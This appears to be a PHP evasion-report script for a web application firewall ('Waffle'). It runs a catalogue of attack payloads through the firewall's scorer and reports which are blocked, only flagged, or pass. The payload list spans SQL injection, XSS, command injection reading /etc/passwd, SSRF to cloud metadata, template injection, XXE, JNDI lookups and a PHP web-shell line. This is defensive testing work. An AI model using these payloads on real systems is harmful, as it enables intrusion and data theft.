<?php
declare(strict_types=1);

// Evasion report: common evasions per attack class, scored with the default thresholds of the Laravel adapter
// (detect 3, block 4). Prints what would only be FLAGGED (detected, below block_threshold) and what PASSES
// (below detect_threshold), then a summary. A report, not a test: it never fails, because the answer depends on the
// calibration (rule weights vs block_threshold), which is a decision recorded in docs/REPUTATION.md, not a bug.
// Usage: php engines/php/probe/evasion.php [--all]   (--all also lists the payloads that are blocked)
require dirname(__DIR__) . "/src/Inspector.php";

use Waffle\Inspector;

const DETECT = 3;
const BLOCK = 4;

$engine = Inspector::load(dirname(__DIR__, 3));
$all = in_array("--all", $argv, true);
$cases = [
 'sqli' => [['id',"1 OR 1=1"],['id',"admin'--"],['id',"1' OR '1'='1"],['id',"1;DROP TABLE users"],['id',"1 AND SLEEP(5)"],['id',"1' AND extractvalue(1,concat(0x7e,version()))--"],['id',"1'/**/UnIoN/**/SeLeCt/**/1,2--"],['id',"1 || 1=1"],['id',"' OR 1#"],['id',"1' WAITFOR DELAY '0:0:5'--"],['sort',"(CASE WHEN 1=1 THEN name ELSE id END)"],['id',"1%27%20or%201=1--"]],
 'xss' => [['q','<svg/onload=alert(1)>'],['q','<img src=x onerror=alert(1)>'],['q','javascript:alert(1)'],['q','<details open ontoggle=alert(1)>'],['q','"><body onpageshow=alert(1)>'],['q','<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;">'],['q','<a href="jav&#x09;ascript:alert(1)">x</a>'],['q','<svg><animate onbegin=alert(1) attributeName=x>'],['q',"'-alert(1)-'"],['q','<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>'],['q','%3Cscript%3Ealert(1)%3C/script%3E']],
 'cmdi' => [['h',';id'],['h','| cat /etc/passwd'],['h','$(whoami)'],['h','`id`'],['h',"127.0.0.1\nid"],['h','a;c\'a\'t /etc/pa\'ss\'wd'],['h','${IFS}cat${IFS}/etc/passwd'],['h','& ping -n 5 127.0.0.1 &']],
 'traversal' => [['f','../../../../etc/passwd'],['f','....//....//etc/passwd'],['f','..%252f..%252fetc%252fpasswd'],['f','..\\..\\windows\\win.ini'],['f','/etc/passwd'],['f','php://filter/convert.base64-encode/resource=index.php'],['f','%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd']],
 'ssrf' => [['url','http://169.254.169.254/latest/meta-data/'],['url','http://127.0.0.1:6379/'],['url','http://2130706433/'],['url','http://0x7f000001/'],['url','http://[::1]/'],['url','http://localtest.me/'],['url','gopher://127.0.0.1:6379/_FLUSHALL'],['url','file:///etc/passwd'],['url','http://0/']],
 'ssti' => [['n','{{7*7}}'],['n','${7*7}'],['n','{{config.__class__.__init__.__globals__}}'],['n','<%= 7*7 %>'],['n','#{7*7}'],['n','{{ \'\'|attr(\'__class__\') }}'],['n','@(1+2)']],
 'nosqli' => [['password[$ne]','1'],['u','{"$gt":""}'],['q','{"$where":"sleep(1000)"}'],['u[$regex]','.*']],
 'redirect' => [['next','//evil.com'],['next','https://evil.com'],['next','/\\evil.com'],['next','https:evil.com'],['url','//evil%2Ecom']],
 'xxe' => [['d','<!DOCTYPE x [<!ENTITY % p SYSTEM "http://e/x.dtd">%p;]>'],['d','<!ENTITY x SYSTEM "file:///etc/passwd">']],
 'jndi/deser/crlf/ldap' => [['h','${jndi:ldap://e/a}'],['h','${${lower:j}ndi:ldap://e/a}'],['d','O:8:"stdClass":0:{}'],['d','rO0ABXNyABFqYXZh'],['h',"x%0d%0aSet-Cookie:a=b"],['u','*)(uid=*))(|(uid=*'],['d','a:1:{i:0;O:4:"Evil":0:{}}']],
 'codei/upload/csv' => [['c','phpinfo();'],['c','system($_GET[c]);'],['file','shell.php'],['file','shell.php.jpg'],['file','a.phtml'],['name','=cmd|\' /C calc\'!A0'],['name','@SUM(1+1)*cmd|\' /C calc\'!A0']],
];
$count = ["BLOK" => 0, "FLAG" => 0, "LOLOS" => 0];
foreach ($cases as $group => $list) {
    foreach ($list as [$param, $value]) {
        $hits = array_values(array_filter($engine->scoreClasses($param, $value), fn (array $c) => $c["score"] > 0));
        usort($hits, fn (array $a, array $b) => $b["score"] <=> $a["score"]);
        $top = $hits[0] ?? null;
        $score = $top["score"] ?? 0;
        $verdict = $score >= BLOCK ? "BLOK" : ($score >= DETECT ? "FLAG" : "LOLOS");
        $count[$verdict]++;
        if ($verdict !== "BLOK" || $all) {
            printf("%-5s %-22s %-14s %s%s\n", $verdict, $group, $param, json_encode($value, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE), $top ? "  -> {$top["class"]}:{$score}" : "");
        }
    }
}
printf("\nblok: %d, hanya ditandai: %d, lolos: %d (dari %d)\n", $count["BLOK"], $count["FLAG"], $count["LOLOS"], array_sum($count));
